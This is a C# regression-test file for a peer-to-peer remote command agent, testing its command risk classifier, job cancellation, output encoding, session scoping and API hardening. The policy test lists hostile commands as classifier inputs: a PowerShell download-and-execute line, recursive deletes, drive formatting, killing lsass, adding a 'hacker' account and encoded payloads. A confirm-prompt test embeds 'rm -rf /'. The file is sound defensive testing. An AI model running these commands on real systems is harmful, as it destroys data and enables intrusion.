using System.Diagnostics;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Text.Json;
using P2PRemote.Agent;
using P2PRemote.Crypto;
using P2PRemote.Host;
using P2PRemote.Session.Channel4;
using P2PRemote.Session.Security;
using P2PRemote.Transport;

namespace P2PRemote.AgentIT;

/// <summary>缺陷报告（AGENT_OPERATION_DEFECT_REPORT）客户端归属项回归测试。</summary>
internal static class DefectRegressionTests
{
    private static Action<string, bool, string?> _sink = null!;

    private static void Check(string name, bool ok, string? detail = null) => _sink(name, ok, detail);

    public static async Task RunAsync(Action<string, bool, string?> check)
    {
        _sink = check;
        await TestPolicyAndConfirmAsync(check).ConfigureAwait(false);
        await TestCancelAndTreeAsync(check).ConfigureAwait(false);
        await TestOutputEncodingAsync(check).ConfigureAwait(false);
        await TestHistoryAndRejectionAsync(check).ConfigureAwait(false);
        await TestApiHardeningAndRolesAsync(check).ConfigureAwait(false);
        await TestAuditRobustnessAsync(check).ConfigureAwait(false);
        await TestTokenStoreCorruptAsync(check).ConfigureAwait(false);
    }

    private static bool IsEvent(JsonElement e, string? eventName = null, string? jobId = null)
    {
        if (!e.TryGetProperty("type", out var t) || t.GetString() != "event")
        {
            return false;
        }
        if (eventName is not null && (!e.TryGetProperty("event", out var ev) || ev.GetString() != eventName))
        {
            return false;
        }
        if (jobId is not null && (!e.TryGetProperty("jobId", out var jid) || jid.GetString() != jobId))
        {
            return false;
        }
        return true;
    }

    private static string Str(JsonElement el, string name) =>
        el.TryGetProperty(name, out var v) && v.ValueKind == JsonValueKind.String ? v.GetString() ?? "" : "";

    private static async Task<(int Status, string JobId, JsonElement Final)> RunJobAsync(
        TestEnv env, TestWsClient ws, string sessionId, object body, int waitMs = 15000)
    {
        int status;
        JsonElement resp = default;
        int attempts = 0;
        while (true)
        {
            (status, resp) = await env.RequestAsync(HttpMethod.Post, $"/v1/sessions/{sessionId}/exec", body).ConfigureAwait(false);
            if (status == 202 || status != 429 || attempts++ >= 20)
            {
                break;
            }
            await Task.Delay(100).ConfigureAwait(false);
        }
        if (status != 202)
        {
            return (status, "", default);
        }
        string jobId = Str(resp, "jobId");
        JsonElement final = await ws.WaitForAsync(e => IsEvent(e, "job.finished", jobId) || IsEvent(e, "job.denied", jobId), waitMs, 0).ConfigureAwait(false);
        return (status, jobId, final);
    }

    private static string ReadAuditFiles(string dir)
    {
        if (!Directory.Exists(dir))
        {
            return string.Empty;
        }
        var sb = new StringBuilder();
        foreach (string file in Directory.EnumerateFiles(dir, "*.jsonl").OrderBy(f => f))
        {
            sb.AppendLine(File.ReadAllText(file));
        }
        return sb.ToString();
    }

    private static async Task<string> RawHttpAsync(int port, string request)
    {
        using var tcp = new TcpClient();
        await tcp.ConnectAsync(IPAddress.Loopback, port).ConfigureAwait(false);
        NetworkStream stream = tcp.GetStream();
        await stream.WriteAsync(Encoding.ASCII.GetBytes(request)).ConfigureAwait(false);
        await stream.FlushAsync().ConfigureAwait(false);
        using var reader = new StreamReader(stream, Encoding.UTF8);
        return await reader.ReadToEndAsync().ConfigureAwait(false);
    }

    private static (string Text, byte[] Bytes, bool AllUtf8, List<string> Encodings) DecodeChunks(JsonElement chunks)
    {
        var text = new StringBuilder();
        var bytes = new List<byte>();
        var encodings = new List<string>();
        bool allUtf8 = true;
        foreach (JsonElement c in chunks.EnumerateArray())
        {
            string enc = Str(c, "encoding");
            encodings.Add(enc);
            string data = Str(c, "data");
            if (enc == "base64")
            {
                allUtf8 = false;
                bytes.AddRange(Convert.FromBase64String(data));
            }
            else
            {
                byte[] raw = Encoding.UTF8.GetBytes(data);
                bytes.AddRange(raw);
                text.Append(data);
            }
        }
        if (!allUtf8)
        {
            text.Clear();
            text.Append(Encoding.UTF8.GetString(bytes.ToArray()));
        }
        return (text.ToString(), bytes.ToArray(), allUtf8, encodings);
    }

    // ---------- DEF-06 / DEF-14 / DEF-15 ----------
    private static Task TestPolicyAndConfirmAsync(Action<string, bool, string?> check)
    {
        var settings = new HostSettings();
        var engine = new ExecPolicyEngine(settings);
        (string Command, string Expected)[] riskCases =
        [
            ("Remove-Item C:\\data -Recurse", "dangerous"),
            ("Remove-Item C:\\data -r -fo", "dangerous"),
            ("ri C:\\data -Recurse -Force", "dangerous"),
            ("del C:\\*.* /s /q", "dangerous"),
            ("rd C:\\data /s /q", "dangerous"),
            ("Format-Volume -DriveLetter D", "dangerous"),
            ("IEX (New-Object Net.WebClient).DownloadString('http://x')", "dangerous"),
            ("$x = 'Set-' + 'Service'; & $x", "dangerous"),
            ("powershell -ExecutionPolicy Bypass -File C:\\a.ps1", "dangerous"),
            ("Stop-Process -Name lsass -Force", "dangerous"),
            ("Stop-Service wuauserv", "admin"),
            ("Set-Service -Name wuauserv -StartupType Disabled", "admin"),
            ("reg add HKLM\\Software\\X /v Y /d Z", "admin"),
            ("New-Item -Path HKLM:\\Software\\X -Force", "admin"),
            ("net user hacker P@ss /add", "admin"),
            ("icacls C:\\data /grant Everyone:F", "admin"),
            ("schtasks /create /tn x /tr y /sc onlogon", "admin"),
            ("Start-Process powershell -Verb RunAs", "admin"),
            ("Get-ChildItem C:\\Users", "normal"),
            ("echo hello", "normal"),
        ];
        var mismatches = new List<string>();
        foreach (var (cmd, expected) in riskCases)
        {
            string actual = engine.ClassifyRisk(cmd);
            if (actual != expected)
            {
                mismatches.Add($"{cmd} => {actual} (期望 {expected})");
            }
        }
        string encDanger = "powershell -EncodedCommand " + Convert.ToBase64String(Encoding.Unicode.GetBytes("IEX 'calc'"));
        string encAdmin = "powershell -e " + Convert.ToBase64String(Encoding.Unicode.GetBytes("Set-Service -Name x -StartupType Disabled"));
        string encDangerRisk = engine.ClassifyRisk(encDanger);
        string encAdminRisk = engine.ClassifyRisk(encAdmin);
        Check("def06-policy-rules-aliases-obfuscation", mismatches.Count == 0 && encDangerRisk == "dangerous" && encAdminRisk == "admin",
            string.Join("; ", mismatches) + $" enc_danger={encDangerRisk} enc_admin={encAdminRisk}");
        string expanded = ExecPolicyEngine.ExpandEncodedCommandsForMatch(encAdmin);
        Check("def06-policy-encoded-command-expanded", expanded.Contains("Set-Service -Name x"), expanded);

        // 参数/协议校验
        ExecRequest Make(string command, string? idem = null, int timeout = 1000, string[]? args = null) => new()
        {
            JobId = "job_pol",
            Command = command,
            Shell = Channel4Protocol.ShellPowerShell,
            TimeoutMs = timeout,
            IdempotencyKey = idem,
            Args = args,
        };
        PolicyEvaluation tooLongIdem = engine.Evaluate(Make("echo hi", new string('k', 257)), false, 0);
        PolicyEvaluation tooManyArgs = engine.Evaluate(Make("echo hi", args: Enumerable.Repeat("a", 65).ToArray()), false, 0);
        PolicyEvaluation badShell = engine.Evaluate(new ExecRequest { JobId = "j", Command = "x", Shell = "bash", TimeoutMs = 1000 }, false, 0);
        PolicyEvaluation badTimeout = engine.Evaluate(Make("x", timeout: -1), false, 0);
        Check("def19-23-policy-input-validation",
            tooLongIdem.DenyCode == Channel4ErrorCodes.InvalidRequest &&
            tooManyArgs.DenyCode == Channel4ErrorCodes.InvalidRequest &&
            badShell.DenyCode == Channel4ErrorCodes.Unsupported &&
            badTimeout.DenyCode == Channel4ErrorCodes.InvalidRequest,
            $"{tooLongIdem.DenyCode}/{tooManyArgs.DenyCode}/{badShell.DenyCode}/{badTimeout.DenyCode}");

        var adminSettings = new HostSettings { AdminAllowed = true };
        var adminEngine = new ExecPolicyEngine(adminSettings);
        ExecRequest adminReq = new() { JobId = "j", Command = "Stop-Service wuauserv", Shell = Channel4Protocol.ShellPowerShell, TimeoutMs = 1000 };
        PolicyEvaluation deniedModeOff = adminEngine.Evaluate(adminReq, sessionAdminEnabled: false, runningJobs: 0);
        PolicyEvaluation allowedModeOn = adminEngine.Evaluate(adminReq, sessionAdminEnabled: true, runningJobs: 0);
        Check("def06-admin-policy-gate",
            deniedModeOff.DenyCode == Channel4ErrorCodes.AdminRequired && allowedModeOn.Allow && allowedModeOn.RiskLevel == "admin",
            $"{deniedModeOff.DenyCode}/{allowedModeOn.Allow}");

        // DEF-14：确认提示展示完整命令（不脱敏）但转义控制字符
        var output = new StringWriter();
        string evil = "echo hi\u001b[31m\npassword=VisibleSecret; rm -rf /";
        var prompt = new ConsoleHostConfirmPrompt(new StringReader("y\n"), output);
        HostConfirmRequest req = new("cf", "job", "ses", "powershell", evil, new[] { "-x\u001b" }, "C:\\tmp\u0007", "line1\nline2", null, "normal", "summary", "111111111", DateTimeOffset.UtcNow.AddSeconds(30));
        HostConfirmDecision decision = prompt.RequestConfirmationAsync(req, CancellationToken.None).GetAwaiter().GetResult();
        string shown = output.ToString();
        Check("def14-confirm-full-command-escaped",
            decision == HostConfirmDecision.Allowed &&
            shown.Contains("\\x1b") && shown.Contains("\\n") && shown.Contains("\\x07") &&
            !shown.Contains('\u001b') && !shown.Contains('\u0007') &&
            shown.Contains("password=VisibleSecret"),
            "控制字符已转义；完整命令未脱敏");
        return Task.CompletedTask;
    }

    // ---------- DEF-03 / DEF-18 ----------
    private static async Task TestCancelAndTreeAsync(Action<string, bool, string?> check)
    {
        // 等待确认阶段取消：立即中断（不等确认超时）
        await using (TestEnv env = await TestEnv.StartAsync(new TestEnvOptions { ConfirmTimeoutMs = 8000 }))
        {
            env.ConfirmPrompt.OnCommand = async (_, ct) =>
            {
                try
                {
                    await Task.Delay(Timeout.Infinite, ct).ConfigureAwait(false);
                    return HostConfirmDecision.Rejected;
                }
                catch (OperationCanceledException)
                {
                    return HostConfirmDecision.TimedOut;
                }
            };
            var (_, open) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "222222222", waitMs = 10000 });
            string sid = Str(open, "sessionId");
            await using var ws = await TestWsClient.ConnectAsync(env.Server.Port, env.Token);
            int start = ws.EventCount;
            var (_, resp) = await env.RequestAsync(HttpMethod.Post, $"/v1/sessions/{sid}/exec", new { command = "echo wait-cancel", timeoutMs = 10000 });
            string jobId = Str(resp, "jobId");
            await ws.WaitForAsync(e => IsEvent(e, "job.waiting_confirm", jobId), 4000, start).ConfigureAwait(false);
            var sw = Stopwatch.StartNew();
            await env.RequestAsync(HttpMethod.Post, $"/v1/jobs/{jobId}/cancel", new { reason = "def03" });
            JsonElement fin = await ws.WaitForAsync(e => IsEvent(e, "job.finished", jobId) || IsEvent(e, "job.denied", jobId), 3000, start);
            long elapsed = sw.ElapsedMilliseconds;
            Check("def03-cancel-during-waiting-confirm-fast",
                IsEvent(fin, "job.finished") && Str(fin.GetProperty("data"), "state") == "cancelled" && elapsed < 1000,
                $"elapsed={elapsed}ms event={Str(fin, "event")} data={fin.GetProperty("data").GetRawText()}");
        }

        // accepted 后立即取消（进程启动前窗口）：不启动进程
        await using (TestEnv env = await TestEnv.StartAsync(new TestEnvOptions
                     {
                         ConfirmTimeoutMs = 3000,
                         StartInfoFactory = spec =>
                         {
                             Thread.Sleep(700);
                             return LoopbackHostTransport.CreateTestStartInfo(spec);
                         },
                     }))
        {
            env.ConfirmPrompt.OnCommand = (_, _) => Task.FromResult(HostConfirmDecision.Allowed);
            var (_, open) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "222222222", waitMs = 10000 });
            string sid = Str(open, "sessionId");
            await using var ws = await TestWsClient.ConnectAsync(env.Server.Port, env.Token);
            string marker = Path.Combine(env.TempDir, "must-not-exist.txt");
            int start = ws.EventCount;
            var (_, resp) = await env.RequestAsync(HttpMethod.Post, $"/v1/sessions/{sid}/exec", new { command = $"echo started > '{marker}'", timeoutMs = 10000 });
            string jobId = Str(resp, "jobId");
            await ws.WaitForAsync(e => IsEvent(e, "job.accepted-noop") || (IsEvent(e, "job.state", jobId) && Str(e.GetProperty("data"), "state") == "running"), 5000, start);
            await env.RequestAsync(HttpMethod.Post, $"/v1/jobs/{jobId}/cancel", new { reason = "accepted-then-cancel" });
            JsonElement fin = await ws.WaitForAsync(e => IsEvent(e, "job.finished", jobId), 5000, start);
            await Task.Delay(200);
            Check("def03-accepted-then-cancel-never-starts-process",
                Str(fin.GetProperty("data"), "state") == "cancelled" && !File.Exists(marker),
                $"state={Str(fin.GetProperty("data"), "state")} marker_exists={File.Exists(marker)}");
        }

        // Linux 进程树强杀：父子进程均无残留
        if (!OperatingSystem.IsWindows())
        {
            await using TestEnv env = await TestEnv.StartAsync(new TestEnvOptions { ConfirmTimeoutMs = 3000, HostCancelGraceMs = 200 });
            env.ConfirmPrompt.OnCommand = (_, _) => Task.FromResult(HostConfirmDecision.Allowed);
            var (_, open) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "222222222", waitMs = 10000 });
            string sid = Str(open, "sessionId");
            await using var ws = await TestWsClient.ConnectAsync(env.Server.Port, env.Token);
            string parentFile = Path.Combine(env.TempDir, "parent.pid");
            string childFile = Path.Combine(env.TempDir, "child.pid");
            int start = ws.EventCount;
            var (_, resp) = await env.RequestAsync(HttpMethod.Post, $"/v1/sessions/{sid}/exec",
                new { command = $"echo $$ > '{parentFile}'; sleep 30 & echo $! > '{childFile}'; wait", timeoutMs = 20000 });
            string jobId = Str(resp, "jobId");
            await ws.WaitForAsync(e => IsEvent(e, "job.state", jobId) && Str(e.GetProperty("data"), "state") == "running", 5000, start);
            for (int i = 0; i < 30 && (!File.Exists(parentFile) || !File.Exists(childFile)); i++)
            {
                await Task.Delay(50);
            }
            await env.RequestAsync(HttpMethod.Post, $"/v1/jobs/{jobId}/cancel", new { reason = "tree" });
            await ws.WaitForAsync(e => IsEvent(e, "job.finished", jobId), 5000, start);
            await Task.Delay(300);
            int parentPid = int.TryParse(File.Exists(parentFile) ? File.ReadAllText(parentFile).Trim() : "", out int pp) ? pp : 0;
            int childPid = int.TryParse(File.Exists(childFile) ? File.ReadAllText(childFile).Trim() : "", out int cp) ? cp : 0;
            bool parentAlive = parentPid > 0 && Directory.Exists($"/proc/{parentPid}");
            bool childAlive = childPid > 0 && Directory.Exists($"/proc/{childPid}");
            Check("def18-cancel-kills-process-tree", parentPid > 0 && childPid > 0 && !parentAlive && !childAlive,
                $"parent={parentPid} alive={parentAlive} child={childPid} alive={childAlive}");
        }
    }

    // ---------- DEF-02 ----------
    private static async Task TestOutputEncodingAsync(Action<string, bool, string?> check)
    {
        await using TestEnv env = await TestEnv.StartAsync(new TestEnvOptions { ConfirmTimeoutMs = 3000 });
        env.ConfirmPrompt.OnCommand = (_, _) => Task.FromResult(HostConfirmDecision.Allowed);
        var (_, open) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "222222222", waitMs = 10000 });
        string sid = Str(open, "sessionId");
        await using var ws = await TestWsClient.ConnectAsync(env.Server.Port, env.Token);

        // 二进制/非 UTF-8 → base64 往返
        if (!OperatingSystem.IsWindows())
        {
            var (status, jobId, fin) = await RunJobAsync(env, ws, sid, new { command = "printf 'A\\377\\376B\\000C'", timeoutMs = 5000 });
            var (_, outBody) = await env.RequestAsync(HttpMethod.Get, $"/v1/jobs/{jobId}/output?afterSeq=0");
            var decoded = DecodeChunks(outBody.GetProperty("chunks"));
            byte[] expected = [0x41, 0xFF, 0xFE, 0x42, 0x00, 0x43];
            Check("def02-binary-output-base64-roundtrip",
                status == 202 && Str(fin.GetProperty("data"), "state") == "exited" &&
                decoded.Encodings.All(e => e == "base64") && decoded.Bytes.SequenceEqual(expected),
                $"encodings={string.Join(",", decoded.Encodings.Distinct())} bytes={Convert.ToHexString(decoded.Bytes)}");
        }
        else
        {
            Check("def02-binary-output-base64-roundtrip", true, "Linux sh 专用用例；Windows 由 winsmoke 覆盖");
        }

        // 大段多字节 UTF-8 跨块（>16KB）不乱码
        if (!OperatingSystem.IsWindows())
        {
            var (status, jobId, fin) = await RunJobAsync(env, ws, sid,
                new { command = "i=0; while [ $i -lt 6000 ]; do printf '中文'; i=$((i+1)); done", timeoutMs = 10000 });
            var (_, outBody) = await env.RequestAsync(HttpMethod.Get, $"/v1/jobs/{jobId}/output?afterSeq=0");
            var decoded = DecodeChunks(outBody.GetProperty("chunks"));
            string expectedText = string.Concat(Enumerable.Repeat("中文", 6000));
            Check("def02-multibyte-utf8-cross-chunk",
                status == 202 && Str(fin.GetProperty("data"), "state") == "exited" &&
                decoded.AllUtf8 && decoded.Text == expectedText && !decoded.Text.Contains('\uFFFD'),
                $"len={decoded.Text.Length} expected={expectedText.Length} utf8={decoded.AllUtf8} replacement={decoded.Text.Contains('\uFFFD')}");
        }

        // 截断边界落在多字节字符中间：不得出现 U+FFFD
        if (!OperatingSystem.IsWindows())
        {
            env.HostSettings.MaxOutputBytes = 1000;
            var (status, jobId, _) = await RunJobAsync(env, ws, sid,
                new { command = "i=0; while [ $i -lt 500 ]; do printf '中'; i=$((i+1)); done", timeoutMs = 5000 });
            env.HostSettings.MaxOutputBytes = 4096;
            var (_, jobBody) = await env.RequestAsync(HttpMethod.Get, $"/v1/jobs/{jobId}");
            var (_, outBody) = await env.RequestAsync(HttpMethod.Get, $"/v1/jobs/{jobId}/output?afterSeq=0");
            var decoded = DecodeChunks(outBody.GetProperty("chunks"));
            JsonElement job = jobBody.GetProperty("job");
            Check("def02-truncation-multibyte-boundary",
                status == 202 && job.GetProperty("truncated").GetBoolean() &&
                job.GetProperty("outputBytes").GetInt64() <= 1000 &&
                decoded.Text.Length == 333 && decoded.Text.All(c => c == '中'),
                $"outputBytes={job.GetProperty("outputBytes").GetInt64()} chars={decoded.Text.Length} hasReplacement={decoded.Text.Contains('\uFFFD')}");
        }
    }

    // ---------- DEF-01 / DEF-08 / DEF-09 / DEF-23 ----------
    private static async Task<(MuxChannel4 Channel, Channel4Server Server, ArqConnection Guest, ArqConnection Host, Task ServerTask, string TempDir)> CreateDirectAsync(
        bool sameOwner, HostJobHistory history, Func<ExecProcessSpec, ProcessStartInfo>? executorFactory = null)
    {
        string tempDir = Path.Combine(Path.GetTempPath(), "p2prm-def-direct-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(tempDir);
        var settings = new HostSettings
        {
            HostId = "222222222",
            AgentEnabled = true,
            ConfirmTimeoutMs = 3000,
            AuditDirectory = Path.Combine(tempDir, "audit"),
            CancelGraceMs = 100,
        };
        var audit = new HostAuditLog(settings.AuditDirectory);
        var visibility = new HostVisibilityTracker();
        var prompt = new MutableHostConfirmPrompt { OnCommand = (_, _) => Task.FromResult(HostConfirmDecision.Allowed) };
        var options = new TransportOptions { ConnectTimeoutMs = 5000 };
        var hostLink = new UdpDatagramLink(new IPEndPoint(IPAddress.Loopback, 0), options: options);
        int port = ((IPEndPoint)hostLink.LocalEndPoint!).Port;
        Task<ArqConnection> acceptTask = ArqConnection.AcceptAsync(hostLink, options);
        ArqConnection guestConn = await ArqConnection.ConnectAsync(
            new UdpDatagramLink(new IPEndPoint(IPAddress.Loopback, 0), new IPEndPoint(IPAddress.Loopback, port), options), options);
        ArqConnection hostConn = await acceptTask.WaitAsync(TimeSpan.FromSeconds(5));
        var executor = new SystemProcessExecutor(executorFactory ?? LoopbackHostTransport.CreateTestStartInfo);
        var server = new Channel4Server(hostConn.GetChannel(MuxChannelIds.Terminal), settings, "ses_host_direct", "111111111", "fp",
            executor, prompt, audit, visibility, history, sameOwner: sameOwner);
        Task serverTask = Task.Run(() => server.RunAsync());
        var channel = new MuxChannel4(guestConn.GetChannel(MuxChannelIds.Terminal), guestConn);
        return (channel, server, guestConn, hostConn, serverTask, tempDir);
    }

    private static async Task<Channel4Message?> ReadUntilAsync(IChannel4Channel channel, Func<Channel4Message, bool> predicate, int timeoutMs)
    {
        using var cts = new CancellationTokenSource(timeoutMs);
        while (!cts.IsCancellationRequested)
        {
            byte[]? raw;
            try
            {
                raw = await channel.ReceiveRawAsync(cts.Token).ConfigureAwait(false);
            }
            catch (OperationCanceledException)
            {
                return null;
            }
            if (raw is null)
            {
                return null;
            }
            if (Channel4Codec.TryDeserialize(raw, out Channel4Message? msg, out _) && msg is not null && predicate(msg))
            {
                return msg;
            }
        }
        return null;
    }

    private static async Task TestHistoryAndRejectionAsync(Action<string, bool, string?> check)
    {
        var history = new HostJobHistory();
        history.Register(new HostJobRecord { JobId = "job_h1", IdempotencyKey = "k", SessionId = "ses_A", HostAuditId = "ha_1" });
        bool scopeOk = history.TryGet(null, "k", "ses_A", out _) &&
                       !history.TryGet(null, "k", "ses_B", out _) &&
                       !history.TryGet("job_h1", null, "ses_B", out _) &&
                       HostJobHistory.Shared is not null;
        Check("def08-09-history-session-scoped-and-shared", scopeOk);

        // 同连接/跨会话幂等作用域 + jobId 重写 + 缺 protocolVersion
        var (channel, server, guest, host, serverTask, tempDir) = await CreateDirectAsync(true, history);
        try
        {
            byte[]? helloRaw = await channel.ReceiveRawAsync().WaitAsync(TimeSpan.FromSeconds(5));
            bool helloOk = helloRaw is not null && Channel4Codec.TryDeserialize(helloRaw, out Channel4Message? hm, out _) && hm is AgentHello;
            string auditPath = Path.Combine(tempDir, "audit");
            await channel.SendAsync(new ExecRequest { JobId = "job_A", SessionId = "ses_A", IdempotencyKey = "k-scope", Shell = "powershell", Command = "echo A", TimeoutMs = 5000 });
            Channel4Message? exitA = await ReadUntilAsync(channel, m => m is ExecExit, 8000);
            await channel.SendAsync(new ExecRequest { JobId = "job_B", SessionId = "ses_A", IdempotencyKey = "k-scope", Shell = "powershell", Command = "echo B", TimeoutMs = 5000 });
            Channel4Message? exitB = await ReadUntilAsync(channel, m => m is ExecExit, 5000);
            await channel.SendAsync(new ExecRequest { JobId = "job_C", SessionId = "ses_B", IdempotencyKey = "k-scope", Shell = "powershell", Command = "echo C", TimeoutMs = 5000 });
            Channel4Message? exitC = await ReadUntilAsync(channel, m => m is ExecExit, 8000);
            string auditText = ReadAuditFiles(auditPath);
            int starts = auditText.Split("\"event\":\"exec_started\"").Length - 1;
            Check("def08-idempotency-replay-rewrites-jobid-and-scopes-session",
                helloOk && exitA is ExecExit ea && ea.State == "exited" &&
                exitB is ExecExit eb && eb.JobId == "job_B" && eb.HostAuditId == ea.HostAuditId &&
                exitC is ExecExit ec && ec.JobId == "job_C" && ec.HostAuditId != ea.HostAuditId && starts == 2,
                $"starts={starts} exitB_job={(exitB as ExecExit)?.JobId} exitC_host={(exitC as ExecExit)?.HostAuditId}");

            await channel.SendBytesAsync(Encoding.UTF8.GetBytes("{\"type\":\"exec_request\",\"jobId\":\"j_np\",\"command\":\"echo x\"}"));
            Channel4Message? err = await ReadUntilAsync(channel, m => m is AgentError, 4000);
            Check("def23-channel4-requires-protocolVersion", err is AgentError ae && ae.Code == Channel4ErrorCodes.Unsupported, (err as AgentError)?.Message);
            await channel.SendBytesAsync(Encoding.UTF8.GetBytes("{\"type\":\"exec_request\",\"protocolVersion\":1,\"jobId\":\"j_bad\",\"command\":\"echo x\",\"idempotencyKey\":\"" + new string('k', 257) + "\"}"));
            Channel4Message? deniedLong = await ReadUntilAsync(channel, m => m is ExecDenied, 4000);
            Check("def23-host-rejects-overlong-idempotencyKey", deniedLong is ExecDenied dl && dl.Code == Channel4ErrorCodes.InvalidRequest, (deniedLong as ExecDenied)?.Code);
        }
        finally
        {
            await channel.DisposeAsync();
            await server.DisposeAsync();
            await guest.DisposeAsync();
            await host.DisposeAsync();
            await serverTask.WaitAsync(TimeSpan.FromSeconds(3)).ContinueWith(_ => { });
            try { Directory.Delete(tempDir, recursive: true); } catch { }
        }

        // Host 侧 sameOwner=false：Session 拒绝 + 所有 exec_request 拒绝并审计
        var (channel2, server2, guest2, host2, task2, tempDir2) = await CreateDirectAsync(false, new HostJobHistory());
        try
        {
            Channel4Message? first = await ReadUntilAsync(channel2, m => m is AgentError || m is AgentHello, 4000);
            await channel2.SendAsync(new ExecRequest { JobId = "job_cross", Shell = "powershell", Command = "echo nope", TimeoutMs = 5000 });
            Channel4Message? denied = await ReadUntilAsync(channel2, m => m is ExecDenied, 4000);
            string audit = ReadAuditFiles(Path.Combine(tempDir2, "audit"));
            Check("def01-host-rejects-cross-account-session-and-exec",
                first is AgentError fe && fe.Code == Channel4ErrorCodes.CrossAccountNotAllowed &&
                denied is ExecDenied dd && dd.Code == Channel4ErrorCodes.CrossAccountNotAllowed &&
                audit.Contains("\"accepted\":false") && audit.Contains("\"sameOwner\":false") && audit.Contains("\"event\":\"exec_denied\""),
                $"{Str((first as AgentError is { } x ? JsonSerializer.SerializeToElement(x) : default), "code")} den={(denied as ExecDenied)?.Code}");
        }
        finally
        {
            await channel2.DisposeAsync();
            await server2.DisposeAsync();
            await guest2.DisposeAsync();
            await host2.DisposeAsync();
            await task2.WaitAsync(TimeSpan.FromSeconds(3)).ContinueWith(_ => { });
            try { Directory.Delete(tempDir2, recursive: true); } catch { }
        }

        // 控制端 API 层面：PeerSameOwner=false → 403 CROSS_ACCOUNT_NOT_ALLOWED；PeerE2e=false → 502 PEER_E2E_UNAVAILABLE
        await using (TestEnv env = await TestEnv.StartAsync(new TestEnvOptions { PeerSameOwner = false }))
        {
            var (st, body) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "222222222", waitMs = 5000 });
            Check("def01-api-cross-account-session-rejected-403", st == 403 && Str(body, "code") == "CROSS_ACCOUNT_NOT_ALLOWED", $"http={st} {body.GetRawText()}");
        }
        await using (TestEnv env = await TestEnv.StartAsync(new TestEnvOptions { PeerE2e = false }))
        {
            var (st, body) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "222222222", waitMs = 5000 });
            Check("def01-api-non-e2e-session-rejected-502", st == 502 && Str(body, "code") == "PEER_E2E_UNAVAILABLE", $"http={st} {body.GetRawText()}");
        }
    }

    // ---------- DEF-17 / DEF-20 / DEF-23 ----------
    private static async Task TestApiHardeningAndRolesAsync(Action<string, bool, string?> check)
    {
        await using (TestEnv env = await TestEnv.StartAsync(new TestEnvOptions { MaxWsConnections = 2 }))
        {
            int port = env.Server.Port;
            string auth = $"Authorization: Bearer {env.Token}\r\n";
            string originResp = await RawHttpAsync(port, $"GET /v1/health HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n{auth}Origin: http://evil.example\r\nConnection: close\r\n\r\n");
            Check("def17-reject-origin-header", originResp.StartsWith("HTTP/1.1 403", StringComparison.Ordinal), originResp.Split('\n')[0].Trim());

            string teResp = await RawHttpAsync(port, $"POST /v1/sessions HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n{auth}Transfer-Encoding: chunked\r\nContent-Type: application/json\r\nConnection: close\r\n\r\n0\r\n\r\n");
            Check("def17-reject-transfer-encoding", teResp.StartsWith("HTTP/1.1 400", StringComparison.Ordinal), teResp.Split('\n')[0].Trim());

            string ctResp = await RawHttpAsync(port, $"POST /v1/sessions HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n{auth}Content-Type: text/plain\r\nContent-Length: 20\r\nConnection: close\r\n\r\n{{\"deviceId\":\"222222222\"}}");
            Check("def17-require-json-content-type", ctResp.StartsWith("HTTP/1.1 400", StringComparison.Ordinal), ctResp.Split('\n')[0].Trim());

            var (curStatus, curBody) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "111111111", waitMs = 1000 });
            Check("def23-exclude-current-device", curStatus == 403 && Str(curBody, "code") == "DEVICE_NOT_ALLOWED", $"http={curStatus} {curBody.GetRawText()}");
            var (waitStatus, waitBody) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "222222222", waitMs = 60001 });
            Check("def23-waitMs-upper-bound", waitStatus == 400 && Str(waitBody, "code") == "VALIDATION_ERROR", $"http={waitStatus}");

            string healthRaw = await RawHttpAsync(port, $"GET /v1/health HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n{auth}Connection: close\r\n\r\n");
            Check("def17-security-headers", healthRaw.Contains("X-Content-Type-Options: nosniff") && healthRaw.Contains("Referrer-Policy: no-referrer"));

            // WS 连接上限
            await using var ws1 = await TestWsClient.ConnectAsync(port, env.Token);
            await using var ws2 = await TestWsClient.ConnectAsync(port, env.Token);
            string wsThird = await RawHttpAsync(port, $"GET /v1/events HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n{auth}Upgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n");
            Check("def17-ws-connection-cap-429", wsThird.StartsWith("HTTP/1.1 429", StringComparison.Ordinal) && wsThird.Contains("RATE_LIMITED"), wsThird.Split('\n')[0].Trim());

            // token 轮换审计（不记录 token 值）
            string oldToken = env.Token;
            string newToken = env.Server.RotateToken();
            string audit = ReadAuditFiles(env.AuditSink.DirectoryPath);
            Check("def20-token-rotation-audited-without-value", audit.Contains("\"action\":\"token_rotated\"") &&
                !audit.Contains(newToken, StringComparison.OrdinalIgnoreCase) && !audit.Contains(oldToken, StringComparison.OrdinalIgnoreCase));
        }

        // 从 allowedDeviceIds 移除设备 → 关闭现有会话
        await using (TestEnv env = await TestEnv.StartAsync(new TestEnvOptions()))
        {
            var (_, open) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "222222222", waitMs = 10000 });
            string sid = Str(open, "sessionId");
            var (pStatus, _) = await env.RequestAsync(HttpMethod.Patch, "/v1/settings", new { allowedDeviceIds = new[] { "333333333" } });
            await Task.Delay(250);
            var (_, getBody) = await env.RequestAsync(HttpMethod.Get, $"/v1/sessions/{sid}");
            var (execStatus, _) = await env.RequestAsync(HttpMethod.Post, $"/v1/sessions/{sid}/exec", new { command = "echo x" });
            Check("def23-removing-allowed-device-closes-session",
                pStatus == 200 && Str(getBody, "state") == "closed" && (execStatus == 409 || execStatus == 403),
                $"state={Str(getBody, "state")} exec={execStatus}");
        }

        // 会话建立过程中关闭（DEF-16：完成后不得覆盖 closed）
